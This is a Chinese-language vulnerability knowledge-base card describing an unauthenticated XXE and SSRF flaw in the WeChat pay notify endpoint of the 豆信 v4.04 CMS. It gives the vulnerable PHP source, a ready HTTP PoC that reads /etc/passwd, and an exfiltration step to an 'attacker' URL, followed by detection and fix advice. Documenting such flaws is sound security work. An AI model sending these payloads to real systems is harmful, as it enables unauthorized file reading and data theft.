---
id: web-generic-xxe-douxin-v404-wechat-notify-simplexml-php-input
title: 豆信 v4.04 微信支付异步通知 /Data/notify.php 用 file_get_contents('php://input') + simplexml_load_string：未禁用外部实体，未授权请求体 XXE
type: scenario
domain: web
path: web/generic/xxe
technique: douxin-wechat-notify-php-input-simplexml-xxe
tags:
- php
- doxin
- cms
- xxe
- simplexml
- php-input
- wechat
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
affected_versions: 豆信 v4.04（原文标注）
verification:
  verified_by: V1289
  verified_at: '2026-12-15T05:18:50+08:00'
  notes: 已对照原文与 img/13 核对：/Data/notify.php 用 php://input + simplexml_load_string(LIBXML_NOCDATA)，print_r 回显与 attach→notify 的 curl 面与源码一致；原文标注豆信 v4.04，affected_versions 一致；原文未给 PoC，卡内 payload 为按代码构造，未本地复现；PHP/libxml 默认加载外部实体的前提未验证。
url: /docs/web/generic/xxe/web-generic-xxe-douxin-v404-wechat-notify-simplexml-php-input/
draft: false
kb_aliases:
- 豆信 XXE
- 微信支付 notify.php XXE
- simplexml_load_string php://input
- php://input XXE
- LIBXML_NOCDATA 不禁外部实体
---

## 一句话结论

豆信 v4.04 的微信支付异步通知处理 `/Data/notify.php` 把 `file_get_contents('php://input')` 的原始 POST 正文直接交给 `simplexml_load_string($xml, 'SimpleXMLElement', LIBXML_NOCDATA)` 再转数组；该文件无鉴权（微信回调入口），XML 解析未禁用外部实体（`LIBXML_NOCDATA` 不是禁实体选项），向该路径 POST 带 `<!DOCTYPE ... <!ENTITY xxe SYSTEM "file:///...">` 的 XML 即可 XXE 读文件。代码还把 `$arr['attach']` 反序列化出 `notify` 后 `curl_exec` 发 POST——顺带是 SSRF 面。

## 原理

- **源码要点（/Data/notify.php，全文即此逻辑）**：
  ```php
  ini_set('always_populate_raw_post_data', -1);
  $xml = file_get_contents('php://input');
  $arr = json_decode(json_encode(simplexml_load_string($xml, 'SimpleXMLElement', LIBXML_NOCDATA)), true);
  print_r($arr);
  $attach = $arr['attach'];
  $params = json_decode($attach, true);
  if ($params['notify']) {
      $notify_url = $params['notify'];
      $ch = curl_init();
      curl_setopt($ch, CURLOPT_URL, $notify_url);
      ...
      curl_exec($ch);
  }
  ```
- **XXE**：`simplexml_load_string` 在 PHP 旧版本（libxml 旧/未调用 `libxml_disable_entity_loader(true)`）默认解析外部实体；`LIBXML_NOCDATA` 只处理 CDATA 节点，不是禁 DTD/实体开关。`php://input` 完全可控、无需登录（微信支付回调设计为公网可达）。
- **代码还 `print_r($arr)` 回显**，若实体被展开进节点，结果直接可见（有回显可能）。
- **额外 SSRF**：`$arr['attach']` 内 JSON 含 `notify` 字段时，会把 `$arr` 作为 POST 体 curl 到任意 `notify_url`——公开回调无签名校验前即可打内网，属另一面。
- **为什么成立**：面向公网的回调器直接用 simplexml 解析不可信 raw body，且没有禁实体/不用 `LIBXML_NONET`/不校验签名，XML 外部实体可读本地文件或发外连。

## 触发条件

- 豆信 v4.04（原文版本），`/Data/notify.php` 可从公网到达（微信支付通知入口）。
- PHP/libxml 允许加载外部实体（旧版 PHP 默认或未禁用）。
- 若利用回显需 `print_r` 输出；否则盲 XXE 用 OOB 外带。

## 利用步骤

1. POST 一个带外部实体的 XML 到 `/Data/notify.php`：
   `<!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><r><attach>&xxe;</attach></r>`
2. 看 `print_r($arr)` 输出（或借 attach→notify 的 curl 把数据带到攻击者 url：`attach={"notify":"http://attacker/?x=..."}` 但 attach 需为 JSON 字符串，XML 实体内容会进 arr）。
3. 需要外带时用外部 DTD + 参数实体将文件内容拼进 URL（盲 XXE）。

## PoC

```http
POST /Data/notify.php HTTP/1.1
Host: target
Content-Type: text/xml

<!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><r><attach>&xxe;</attach></r>
```

## 变体与关联

- 同类“微信支付/回调 simplexml_load_string(php://input) 未禁实体”：[[web-generic-xxe-metinfo-600-pay-donotify-rawpost-oob]]、[[web-generic-xxe-scms-weixin-simplexml-oob]]。
- 盲 XXE 外带骨架：[[web-generic-xxe-oob-exfil]]。
- 边界：PHP 8 默认不加载外部实体；开了 libxml_disable_entity_loader 也失效；`LIBXML_NONET` 只禁网络不禁本地文件。

## 检测与防御

- 修复：`libxml_disable_entity_loader(true)`（旧 PHP）/升级 PHP8；`simplexml_load_string($xml, 'SimpleXMLElement', LIBXML_NONET | LIBXML_NOCDATA)` 且不解析 DTD 外部实体；校验微信签名后再处理。
- 检测：POST `/Data/notify.php` body 含 `<!DOCTYPE`、`ENTITY`、`SYSTEM`；异常出站请求。
- 防御：回调入口验签；WAF 拦 XML DOCTYPE（补充）。
